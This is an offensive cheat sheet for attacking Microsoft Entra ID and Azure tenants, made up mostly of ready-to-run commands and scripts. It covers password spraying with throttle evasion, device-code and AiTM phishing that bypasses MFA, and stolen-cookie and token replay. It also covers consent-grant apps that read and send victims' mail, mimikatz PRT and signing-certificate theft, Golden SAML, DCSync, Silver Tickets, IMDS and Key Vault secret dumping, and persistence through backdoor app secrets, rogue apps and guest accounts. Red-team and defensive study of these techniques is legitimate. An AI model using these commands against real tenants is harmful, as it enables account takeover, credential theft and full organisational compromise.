# Azure AD / Entra ID Attacks

Microsoft Entra ID (formerly Azure Active Directory) controls authentication across Microsoft 365, Azure subscriptions, and federated SaaS applications. Hybrid deployments bridge cloud identities with on-premises Active Directory through Entra Connect (`MSOL_*`), Seamless SSO (`AZUREADSSOACC$`), Hybrid Joined devices, and AD FS.

---

## 1. Architecture & Token Model

```text
Entra ID Tenant
├── Users       -> Cloud-only | Synced (Entra Connect from on-prem AD)
├── Groups      -> Security (RBAC) | M365 | Dynamic (rule-based membership)
├── Apps / SPs  -> App Registrations | Service Principals | Managed Identities
├── Roles       -> Entra Directory Roles (Global Admin, Privileged Role Admin) | Azure RBAC
├── Devices     -> Azure AD Joined (PRT) | Hybrid AD Joined | Registered (BYOD)
└── Federation  -> Entra Connect (PHS / PTA) | AD FS | Seamless SSO
```

| Token Type | Lifetime | Primary Use | Operational Value |
|---|---|---|---|
| **Access Token** | `1` hour | MS Graph / ARM / Key Vault API calls | Short-lived bearer token in memory/cache |
| **Refresh Token** | `90` days | Mint new access tokens across scopes | Survives password resets if not revoked |
| **Primary Refresh Token (PRT)** | Device-bound | Seamless SSO on AAD/Hybrid Joined devices | Extracts session key -> PRT cookie (`x-ms-RefreshTokenCredential`) |
| **SAML Token** | `1` hour default | Federated auth (AD FS -> Entra ID) | Forged offline with AD FS token-signing key ([AD FS Attacks](adfs.md)) |
| **ID Token** | `1` hour | OpenID Connect identity claim | Authentication assertion only |

---

## 2. Unauthenticated Reconnaissance

All public tenant metadata queries below generate zero Entra ID sign-in logs.

```powershell
Install-Module AADInternals -Scope CurrentUser
Import-Module AADInternals

# Tenant ID, domain count, auth endpoints & Managed vs Federated status
Invoke-AADIntReconAsOutsider -DomainName '<DOMAIN>'
Get-AADIntLoginInformation -UserName '<USERNAME>@<DOMAIN>'
Get-AADIntTenantID -Domain '<DOMAIN>'
Invoke-AADIntUserEnumerationAsOutsider -UserName '<USERNAME>@<DOMAIN>'

# Enumerate Azure storage/vault subdomains via MicroBurst
Import-Module .\MicroBurst.psm1
Invoke-EnumerateAzureSubDomains -Base '<DOMAIN_BASE>'
```

```bash
# Public OIDC / UserRealm endpoints (NamespaceType = Federated vs Managed; authlogon URL = Seamless SSO)
curl -s "https://login.microsoftonline.com/<DOMAIN>/.well-known/openid-configuration"
curl -s "https://login.microsoftonline.com/<DOMAIN>/v2.0/.well-known/openid-configuration" | jq '.issuer'
curl -s "https://login.microsoftonline.com/getuserrealm.srf?login=<USERNAME>@<DOMAIN>&json=1"

# Email validation (o365creeper)
python3 o365creeper.py -f <USERS_FILE> -o valid_emails.txt
```

---

## 3. Authenticated Enumeration (`ROADtools`, PowerShell, Graph & Azure CLI)

```bash
# ROADtools full tenant dump + offline SQLite GUI + Conditional Access gap analysis
pip install roadtools
roadrecon auth -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>'
roadrecon auth --device-code -t '<DOMAIN>'
roadrecon gather
roadrecon-gui                     # http://127.0.0.1:5000
roadrecon plugin policies         # Outputs policies.json
```

```powershell
# AzureAD PowerShell module
Import-Module AzureAD
Connect-AzureAD -Credential $creds

Get-AzureADUser -All $true
Get-AzureADUser -Filter "userType eq 'Guest'"
Get-AzureADUser -ObjectId '<USERNAME>@<DOMAIN>' | Select-Object *
Get-AzureADGroup -All $true
Get-AzureADGroupMember -ObjectId '<GROUP_ID>'
Get-AzureADDirectoryRole
$ga = Get-AzureADDirectoryRole | Where-Object { $_.DisplayName -eq 'Global Administrator' }
Get-AzureADDirectoryRoleMember -ObjectId $ga.ObjectId

# Service principals, high-priv app role assignments, devices & Conditional Access
Get-AzureADServicePrincipal -All $true
Get-AzureADApplication -All $true
Get-AzureADServicePrincipal -All $true | ForEach-Object {
    Get-AzureADServiceAppRoleAssignment -ObjectId $_.ObjectId | Where-Object { $_.PrincipalType -eq 'ServicePrincipal' }
}
Get-AzureADDevice -All $true
Get-AzureADMSConditionalAccessPolicy
```

```bash
# Direct MS Graph API queries
TOKEN=$(curl -s -X POST "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token" \
  -d "client_id=<CLIENT_ID>&scope=https://graph.microsoft.com/.default&grant_type=password&username=<USERNAME>@<DOMAIN>&password=<PASSWORD>" | jq -r '.access_token')
curl -s -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/users"
curl -s -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/groups?\$select=displayName,id,groupTypes"
curl -s -H "Authorization: Bearer $TOKEN" "https://graph.microsoft.com/v1.0/servicePrincipals/<SP_ID>/appRoleAssignments"

# Azure CLI (identity, RBAC subscriptions, Key Vaults)
az login -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>'
az ad signed-in-user show
az ad user list --output table
az ad group list --output table
az ad sp list --all --output table
az account list --output table
az role assignment list --all --output table
az resource list --output table
az keyvault list --output table
az keyvault secret list --vault-name '<VAULT_NAME>' --output table
```

---

## 4. Password Spraying & Legacy Auth

Entra ID smart lockout defaults near `10` bad attempts / `1` minute; spray `1` candidate per lockout window and route through FireProx/API Gateway when IP-throttled.

```powershell
Import-Module .\MSOLSpray.ps1
Invoke-MSOLSpray -UserList <USERS_FILE> -Password '<PASSWORD>' -OutFile results.txt -Verbose
Invoke-MSOLSpray -UserList <USERS_FILE> -Password '<PASSWORD>' -Force
Invoke-MSOLSpray -UserList <USERS_FILE> -Password '<PASSWORD>' -URL 'https://<API_GW_ID>.execute-api.us-east-1.amazonaws.com/fireprox'
```

```bash
# MSOLSpray Python, TeamFiltration (Teams user enum + spray), and o365spray
python3 MSOLSpray.py --userlist <USERS_FILE> --password '<PASSWORD>' --out valid.txt --force
python3 MSOLSpray.py --userlist <USERS_FILE> --password '<PASSWORD>' --url 'https://<GATEWAY>.execute-api.us-east-1.amazonaws.com/fireprox'

dotnet run -- --outpath ./output --enumerate --domain '<DOMAIN>'
dotnet run -- --outpath ./output --spray --password '<PASSWORD>' --sleep 60

python3 o365spray.py --validate --domain '<DOMAIN>'
python3 o365spray.py --spray -U <USERS_FILE> -P <PASSWORDS_FILE> --domain '<DOMAIN>' --module msol
curl -u '<USERNAME>@<DOMAIN>:<PASSWORD>' "https://outlook.office365.com/mapi/emsmdb/?MailboxId=<USERNAME>@<DOMAIN>"
```

| Error Code | Interpretation | Next Action |
|---|---|---|
| `AADSTS50126` | Invalid password (user exists) | Keep username in valid target list |
| `AADSTS50053` | Account locked out | Pause spray window |
| `AADSTS50057` | Account disabled | Remove from spray list |
| `AADSTS50055` | Valid password (expired) | Target SSPR / password update |
| `AADSTS50076` | Valid password (MFA required) | Pivot to Device Code or AiTM phishing |
| `AADSTS50079` | Valid password (MFA unconfigured) | Test legacy auth (`IMAP`/`SMTP`/`MAPI`) |
| `AADSTS70011` / `AADSTS700016` / `AADSTS50014` | Invalid scope / app ID / tenant | Check request parameters |

---

## 5. Phishing & OAuth Token Capture (MFA Bypass)

### Device Code Phishing (`TokenTactics` & `AADInternals`)

Victim enters a genuine Microsoft code at `https://microsoft.com/devicelogin` and completes MFA while the attacker polls for the `access_token` (`1h`) + `refresh_token` (`90d`).

```powershell
# TokenTactics
Import-Module .\TokenTactics.ps1
Get-AzureToken -Client Graph
Invoke-RefreshToMSGraphToken -refreshToken $response.refresh_token -tenantid '<TENANT_ID>'
Invoke-RefreshToAzureManagementToken -refreshToken $response.refresh_token -tenantid '<TENANT_ID>'
Invoke-RefreshToSharePointToken -refreshToken $response.refresh_token -tenantid '<TENANT_ID>'
Dump-OWAMailboxViaMSGraphApi -AccessToken $MSGraphToken.access_token -mailFolder Inbox

# AADInternals
Import-Module AADInternals
$deviceCode = New-AADIntDeviceCode -ClientId '1950a258-227b-4e31-a9cf-717495945fc2'
Write-Host "Enter $($deviceCode.user_code) at $($deviceCode.verification_uri)"
$tokens = Get-AADIntAccessTokenWithDeviceCode -DeviceCode $deviceCode
```

| High-Value First-Party Client ID | Application |
|---|---|
| `1950a258-227b-4e31-a9cf-717495945fc2` | Azure PowerShell |
| `04b07795-8ddb-461a-bbee-02f9e1bf7b46` | Azure CLI |
| `d3590ed6-52b3-4102-aeff-aad2292ab01c` | Microsoft Office (Global) |
| `00b41c95-dab0-4487-9791-b9d2c32c80f2` | Office Mobile (Global) |
| `872cd9fa-d31f-45e0-9eab-6e460a02d1f` | Azure Active Directory PowerShell |

### AiTM Proxy (`Evilginx2` / `Modlishka`) & Cookie Replay

```bash
# Evilginx2 setup with o365 phishlet -> captures ESTSAUTH + ESTSAUTHPERSISTENT cookies
sudo ./evilginx -p ./phishlets -developer
# Inside prompt:
# config domain <PHISH_DOMAIN>
# config ipv4 <VPS_IP>
# phishlets hostname o365 login.<PHISH_DOMAIN>
# phishlets enable o365
# lures create o365
# lures get-url 0
# sessions

# Modlishka JSON config alternative -> ./modlishka -config modlishka.json
```

```python
# Replay captured ESTSAUTH cookies (or inject via browser DevTools)
import requests
session = requests.Session()
session.cookies.update({
    "ESTSAUTH": "<ESTSAUTH_COOKIE>",
    "ESTSAUTHPERSISTENT": "<ESTSAUTHPERSISTENT_COOKIE>"
})
resp = session.get("https://outlook.office365.com/")
```

### Illicit OAuth Consent Grant (`365-Stealer` / Manual App)

Register a multi-tenant App Registration in an attacker tenant requesting non-admin delegated scopes (`User.Read Mail.Read Files.Read Mail.Send offline_access`), send the `/common/oauth2/v2.0/authorize` link, and exchange the authorization `code` at `/oauth2/v2.0/token` to retain a `90`-day `refresh_token`.

```python
import requests

TOKEN_URL = "https://login.microsoftonline.com/common/oauth2/v2.0/token"
tokens = requests.post(TOKEN_URL, data={
    "client_id": "<APP_CLIENT_ID>",
    "client_secret": "<CLIENT_SECRET>",
    "redirect_uri": "https://<CALLBACK_HOST>/callback",
    "grant_type": "authorization_code",
    "code": "<AUTH_CODE>",
    "scope": "Mail.Read Files.Read User.Read offline_access"
}).json()

headers = {"Authorization": f"Bearer {tokens['access_token']}"}
emails = requests.get("https://graph.microsoft.com/v1.0/me/messages", headers=headers).json()
files = requests.get("https://graph.microsoft.com/v1.0/me/drive/root/children", headers=headers).json()
me = requests.get("https://graph.microsoft.com/v1.0/me", headers=headers).json()

# Renew with refresh_token or send mail via /v1.0/me/sendMail when Mail.Send is consented
requests.post("https://graph.microsoft.com/v1.0/me/sendMail", headers=headers, json={
    "message": {
        "subject": "<SUBJECT>",
        "body": {"contentType": "Text", "content": "<MESSAGE_BODY>"},
        "toRecipients": [{"emailAddress": {"address": "<TARGET_USER>@<DOMAIN>"}}]
    }
})
```

```bash
# Automated 365-Stealer toolkit
python3 365-Stealer.py --run-app
python3 365-Stealer.py --refresh-all
python3 365-Stealer.py --read-emails all
python3 365-Stealer.py --read-files all
```

---

## 6. Token Theft, Pass-the-Token & Pass-the-PRT

### Windows Token Cache Locations

| Client | Location |
|---|---|
| **Azure CLI (`az`)** | `~/.azure/accessTokens.json` (legacy), `~/.azure/msal_token_cache.json` (MSAL) |
| **Azure PowerShell** | `C:\Users\<USERNAME>\.Azure\TokenCache.dat`, `HKCU:\Software\Microsoft\Azure\AzureRmContextSettings` |
| **VS Code / Teams / Office** | `AppData\Roaming\Code\User\globalStorage\`, `Teams\Cookies`, `Teams\Local Storage\leveldb\` |
| **Browsers (DPAPI)** | `AppData\Local\<BROWSER>\User Data\Default\Cookies` |

```powershell
# Harvest and reuse access / refresh tokens
Get-Content "$env:USERPROFILE\.azure\msal_token_cache.json"
az account get-access-token --resource https://management.azure.com/
az account get-access-token --resource https://graph.microsoft.com/

$ctx = Get-AzContext
Connect-AzAccount -AccessToken '<ACCESS_TOKEN>' -AccountId '<USERNAME>@<DOMAIN>'
Connect-AzureAD -AadAccessToken '<GRAPH_TOKEN>' -AccountId '<USERNAME>@<DOMAIN>' -TenantId '<TENANT_ID>'

# TokenTactics resource hopping + Teams dump
Import-Module .\TokenTactics.ps1
$newToken = Invoke-RefreshToMSGraphToken -refreshToken '<REFRESH_TOKEN>' -tenantid '<TENANT_ID>'
$armToken = Invoke-RefreshToAzureManagementToken -refreshToken '<REFRESH_TOKEN>' -tenantid '<TENANT_ID>'
$o365Token = Invoke-RefreshToO365Token -refreshToken '<REFRESH_TOKEN>' -tenantid '<TENANT_ID>'
$spToken = Invoke-RefreshToSharePointToken -refreshToken '<REFRESH_TOKEN>' -tenantid '<TENANT_ID>'
$kvToken = Invoke-RefreshToKeyVaultToken -refreshToken '<REFRESH_TOKEN>' -tenantid '<TENANT_ID>'
Invoke-DumpTeamsMessages -accessToken $newToken.access_token
```

### Pass-the-PRT (CloudAP) & Pass-the-Certificate

Non-TPM Azure AD Joined and Hybrid Joined endpoints allow local administrators/`SYSTEM` to extract the PRT + derived session key from LSASS (`sekurlsa::cloudap`) and mint a PRT cookie (`x-ms-RefreshTokenCredential`).

```cmd
mimikatz.exe "privilege::debug" "sekurlsa::cloudap" exit
```

```powershell
# Mint PRT cookie with AADInternals and open Office 365 (or inject x-ms-RefreshTokenCredential in browser DevTools)
$SKey = [convert]::ToBase64String([byte[]] ('<DERIVED_KEY_HEX>' -replace '..', '0x$&,' -split ',' -ne ''))
$PRTCookie = New-AADIntUserPRTToken -RefreshToken '<PRT>' -SessionKey $SKey -GetNonce
Open-AADIntOffice365WithPRTToken -PRTToken $PRTCookie

# Cloud Kerberos Trust device certificate -> PRT
$cert = Get-Item 'Cert:\LocalMachine\My\<CERT_THUMBPRINT>'
Export-PfxCertificate -Cert $cert -FilePath device.pfx -Password $secpw
$prt = Get-AADIntUserPRTToken -Certificate $cert -Domain '<DOMAIN>'
```

---

## 7. Hybrid Identity, Golden SAML, Entra Connect & Seamless SSO

> **Deep-Dive Note:** See [AD FS Attacks](adfs.md) for full `ADFSDump`, `DKM` extraction, `ADFSpoof`, `MagicWeb`, `FoggyWeb`, `PTASpy`, and Silver SAML workflows.

```cmd
:: Export AD FS token-signing certificate via Mimikatz CNG or certutil (local admin on AD FS server)
.\ADFSDump.exe
mimikatz.exe "privilege::debug" "crypto::capi" "crypto::certificates /export /systemstore:LOCAL_MACHINE" exit
certutil -store -enterprise MY "ADFS Token Signing"
certutil -exportpfx -enterprise MY <CERT_SERIAL> adfs_signing.pfx <PFX_PASSWORD>
```

```powershell
# PowerShell AD FS export & AADInternals Golden SAML -> Entra ID Graph / Office 365 (Event ID 70 on AD FS server)
$cert = (Get-AdfsCertificate -CertificateType 'Token-Signing').Certificate
[System.IO.File]::WriteAllBytes('C:\adfs_signing.pfx', $cert.Export([System.Security.Cryptography.X509Certificates.X509ContentType]::Pfx, '<PFX_PASSWORD>'))

Import-Module AADInternals
$ImmutableID = [Convert]::ToBase64String((Get-ADUser -Identity '<TARGET_USER>' -Properties ObjectGUID).ObjectGUID.ToByteArray())
$SAMLToken = New-AADIntSAMLToken -UserName '<TARGET_USER>@<DOMAIN>' -ImmutableID $ImmutableID -PfxFileName 'adfs_signing.pfx' -Issuer 'http://<ADFS_HOST>/adfs/services/trust'
Get-AADIntAccessTokenForAADGraph -SAMLToken $SAMLToken -SaveToCache
Open-AADIntOffice365WithSAMLToken -SAMLToken $SAMLToken
```

### Entra Connect (`MSOL_*`) & Seamless SSO (`AZUREADSSOACC$`)

Entra Connect's sync account (`MSOL_<HEX>`) holds **DCSync** rights (`DS-Replication-Get-Changes*`) on on-premises AD, with its encrypted password stored in the local SQL Express DB on the Entra Connect server. Separately, Seamless SSO creates `AZUREADSSOACC$` whose Kerberos key rarely rotates, permitting forged Silver Tickets to `https://autologon.microsoftazuread-sso.com/`.

```powershell
# On Entra Connect server (local admin): decrypt MSOL_* sync account
# Tools: azuread_decrypt_msol.ps1 / azuread_decrypt_msol_v2.ps1 (@xpn) or adconnectdump
python adconnectdump.py
python adconnectdump.py -d <DC_IP>
```

```cmd
:: DCSync with recovered MSOL_* account -> full on-prem AD compromise
.\mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /user:Administrator /authuser:<MSOL_ACCOUNT> /authdomain:<NETBIOS> /authpassword:<MSOL_PASSWORD>" exit

:: Seamless SSO Silver Ticket (target: aadg.windows.net.nsatc.net)
.\mimikatz.exe "lsadump::dcsync /user:AZUREADSSOACC$" exit
.\mimikatz.exe "kerberos::golden /user:<TARGET_USER> /domain:<DOMAIN> /sid:<DOMAIN_SID> /target:aadg.windows.net.nsatc.net /rc4:<AZUREADSSOACC_NT_HASH> /ptt" exit
```

```bash
impacket-secretsdump -dc-ip <DC_IP> '<NETBIOS>/<MSOL_ACCOUNT>:<MSOL_PASSWORD>@<DC_IP>'
```

---

## 8. Azure & Entra ID Privilege Escalation, Managed Identities & Persistence

### High-Value Entra Roles

| Role | Abuse Path |
|---|---|
| **Global Administrator** | Full tenant control, self-activate PIM, grant Graph roles |
| **Privileged Role Administrator** | Assign any directory role including Global Admin |
| **Application / Cloud App Admin** | Add client secrets to privileged App Registrations / SPs |
| **Hybrid Identity Administrator** | Modify Entra Connect configuration -> on-prem `DCSync` pivot |
| **User / Authentication / Helpdesk Admin** | Modify dynamic-group attributes (`Department`, `JobTitle`) or non-admin passwords/MFA |

### Dynamic Groups, App Owners & Self-Promotion

```powershell
# 1. Dynamic Group attribute abuse
Get-AzureADMSGroup -Filter "groupTypes/any(c:c eq 'DynamicMembership')" | Select-Object DisplayName, MembershipRule
Set-AzureADUser -ObjectId '<USER_OBJ_ID>' -Department 'Engineering'

# 2. Owned App / Service Principal secret injection -> client_credentials token
Get-AzureADApplication -All $true | ForEach-Object {
    if ((Get-AzureADApplicationOwner -ObjectId $_.ObjectId).ObjectId -contains '<USER_OBJ_ID>') {
        Write-Host "[+] Owner of: $($_.DisplayName) ($($_.AppId))"
        Get-AzureADServiceAppRoleAssignment -ObjectId $_.ObjectId
    }
}
$app = Get-AzureADApplication -Filter "displayName eq '<TARGET_APP>'"
$cred = New-AzureADApplicationPasswordCredential -ObjectId $app.ObjectId -CustomKeyIdentifier 'backdoor' -EndDate (Get-Date).AddYears(2)
$token = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/<TENANT_ID>/oauth2/v2.0/token" -Body @{
    grant_type = 'client_credentials'; client_id = $app.AppId; client_secret = $cred.Value; scope = 'https://graph.microsoft.com/.default'
}

# 3. Direct Global Admin elevation (with Privileged Role Admin)
$ga = Get-AzureADDirectoryRole | Where-Object { $_.DisplayName -eq 'Global Administrator' }
Add-AzureADDirectoryRoleMember -ObjectId $ga.ObjectId -RefObjectId '<CONTROLLED_OBJ_ID>'
```

### Managed Identities (IMDS), Key Vaults, Azure Arc & `BARK`

```bash
# Inside compromised Azure VM / Function / Container -> IMDS tokens (ARM, Graph, Key Vault)
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com/"
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net"
az rest --method GET --url "https://management.azure.com/subscriptions?api-version=2020-01-01" --headers "Authorization=Bearer <ACCESS_TOKEN>"

# Dump Key Vault secrets
az keyvault list --output table
az keyvault secret list --vault-name '<VAULT_NAME>' --output table
az keyvault secret show --vault-name '<VAULT_NAME>' --name '<SECRET_NAME>'

# On-prem Azure Arc host -> local HIMDS managed identity token (lateral to cloud RBAC)
az connectedmachine list --output table
curl -H "Authorization: Basic $(echo -n 'challenge' | base64)" "http://localhost:40342/metadata/identity/oauth2/token?resource=https://management.azure.com/"
```

```powershell
# PowerShell IMDS & BARK
$res = Invoke-WebRequest -Uri 'http://169.254.169.254/metadata/identity/oauth2/token' -Headers @{Metadata='true'} -Body @{'api-version'='2018-02-01'; resource='https://management.azure.com/'}
Connect-AzAccount -AccessToken ($res.Content | ConvertFrom-Json).access_token -AccountId '<MI_OBJ_ID>'

Import-Module .\BARK.ps1
$jwt = Get-MSGraphTokenWithClientCredentials -ClientID '<APP_ID>' -ClientSecret '<CLIENT_SECRET>' -TenantID '<TENANT_ID>'
Get-AllAzureADUsers -Token $jwt.access_token
Get-AllAzureADApps -Token $jwt.access_token
Get-AllAzureADServicePrincipals -Token $jwt.access_token
New-AppRegSecret -AppObjectID '<APP_OBJ_ID>' -Token $jwt.access_token
```

### Cloud Persistence (App Secrets, Guest Accounts, New Apps & PIM)

```powershell
# Guest invitation + privileged group assignment
$inv = New-AzureADMSInvitation -InvitedUserEmailAddress '<ATTACKER_EMAIL>' -InviteRedirectUrl 'https://myapps.microsoft.com' -SendInvitationMessage $false
Add-AzureADGroupMember -ObjectId '<PRIVILEGED_GROUP_ID>' -RefObjectId $inv.InvitedUser.Id

# Register rogue OAuth app with Directory.ReadWrite.All + admin consent
$app = New-AzureADApplication -DisplayName 'Microsoft Graph Connector'
$sp = Get-AzureADServicePrincipal -Filter "appId eq '$($app.AppId)'"
$graph = Get-AzureADServicePrincipal -Filter "appId eq '00000003-0000-0000-c000-000000000000'"
$perm = $graph.AppRoles | Where-Object { $_.Value -eq 'Directory.ReadWrite.All' }
New-AzureADServiceAppRoleAssignment -ObjectId $sp.ObjectId -PrincipalId $sp.ObjectId -ResourceId $graph.ObjectId -Id $perm.Id
New-AzureADApplicationPasswordCredential -ObjectId $app.ObjectId

# Self-activate eligible PIM role via Graph API
Invoke-RestMethod -Method POST -Uri 'https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignmentScheduleRequests' `
  -Headers @{Authorization="Bearer $token"; 'Content-Type'='application/json'} `
  -Body (@{action='selfActivate'; principalId='<USER_OBJ_ID>'; roleDefinitionId='<GA_ROLE_ID>'; directoryScopeId='/'; justification='Maintenance'; scheduleInfo=@{startDateTime=(Get-Date -Format 'o'); expiration=@{type='AfterDuration'; duration='PT8H'}}} | ConvertTo-Json -Depth 5)
```

---

## 9. `AzureHound`, BloodHound Cypher & `PowerZure`

```bash
# AzureHound collection (password, refresh token, or service principal)
./azurehound -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' list --tenant '<DOMAIN>' -o azurehound.json
./azurehound -r '<REFRESH_TOKEN>' list --tenant '<DOMAIN>' -o azurehound.json
./azurehound --app '<CLIENT_ID>' --secret '<CLIENT_SECRET>' --tenant '<DOMAIN>' list -o azurehound.json
```

```cypher
// Shortest paths to Global Admin / Subscription Owner
MATCH p=shortestPath((u:AZUser)-[*1..]->(r:AZRole {displayname:"Global Administrator"})) RETURN p
MATCH p=shortestPath((u:AZUser)-[*1..]->(r:AZRole {displayname:"Owner"})) RETURN p

// Over-privileged Service Principals, App Owners, Managed Identities & Guests
MATCH (sp:AZServicePrincipal)-[:AZAppRoleAssignment]->(r) WHERE r.value = "Directory.ReadWrite.All" RETURN sp.displayname, r.value
MATCH (n)-[:AZOwns]->(app:AZApp) WHERE app.displayname CONTAINS "Graph" RETURN n.displayname, app.displayname
MATCH (mi:AZManagedIdentity)-[:AZHasRole]->(role) WHERE role.displayname IN ["Owner","Contributor","User Access Administrator"] RETURN mi.displayname, role.displayname
MATCH (u:AZUser {usertype:"Guest"})-[:MemberOf]->(g:AZGroup) RETURN u.displayname, g.displayname
```

```powershell
# PowerZure post-compromise toolkit
Import-Module .\PowerZure.psm1
Show-AzureCurrentUser
Get-AzureCurrentUserPrivileges
Get-AzureSubscriptions
Get-AzureResourceGroups
Get-AzureVMs
Get-AzureKeyVaultContent -VaultName '<VAULT_NAME>'
Get-AzureVMManagedIdentityToken -VM '<VM_NAME>' -Resource 'https://management.azure.com/'
Invoke-AzureRunCommand -VM '<VM_NAME>' -ResourceGroup '<RG_NAME>' -Command 'whoami; hostname'
Get-AzureStorageAccounts
Get-AzureStorageAccountContent
```

---

## 10. Key Endpoints, Scopes, MITRE Cloud Map & Decision Tree

- **Core OAuth / Graph / ARM Endpoints:** `/<TENANT_ID>/oauth2/v2.0/authorize`, `/token`, `https://microsoft.com/devicelogin`, `https://graph.microsoft.com/v1.0/{me,users,groups,servicePrincipals,applications,roleManagement/directory/roleAssignments}`, `https://management.azure.com/subscriptions?api-version=2020-01-01`, `http://169.254.169.254/metadata/identity/oauth2/token`, `https://autologon.microsoftazuread-sso.com/`.
- **Common Scopes:** `https://graph.microsoft.com/.default`, `Mail.Read`, `Directory.ReadWrite.All`, `https://management.azure.com/.default`, `https://management.azure.com/user_impersonation`, `https://vault.azure.net/.default`, `https://graph.windows.net/`, `https://management.core.windows.net/`, `offline_access`.
- **MITRE Cloud ATT&CK:** `T1590`/`T1589` (Recon), `T1110.003` (Spray), `T1528` (Token Theft / Consent Grant / Device Code), `T1557` + `T1539` (AiTM Cookie Theft), `T1606` / `T1606.002` (PRT / Golden SAML), `T1003.006` (`MSOL` DCSync), `T1078.004` + `T1098.003` (Cloud Roles & MI), `T1098.001` (App Secret Backdoor), `T1136.003` (Guest Account), `T1550.001` (Legacy Auth), `T1021` (Azure Arc).
- **Additional Tools:** `Stormspotter` (Azure object graph), `SkyArk` (shadow admins discovery).

```text
Entra ID / M365 Assessment Flow
├── No creds yet     -> Invoke-AADIntReconAsOutsider -> o365creeper -> Spray (MSOLSpray / TeamFiltration) OR Device Code / AiTM / Consent Grant
├── Low-priv user    -> roadrecon + AzureHound -> Check Dynamic Groups, App Ownerships, & AADC Hybrid paths
├── App / Role Admin -> Inject App client secret -> client_credentials token OR activate PIM / Global Admin
├── Azure VM / Arc   -> IMDS (169.254.169.254) / HIMDS (40342) -> Key Vault secrets -> ARM / Graph lateral
└── Global / Hybrid  -> Extract MSOL_* (DCSync on-prem) | AD FS Golden SAML ([AD FS Attacks](adfs.md)) | Guest + App Secret persistence
```
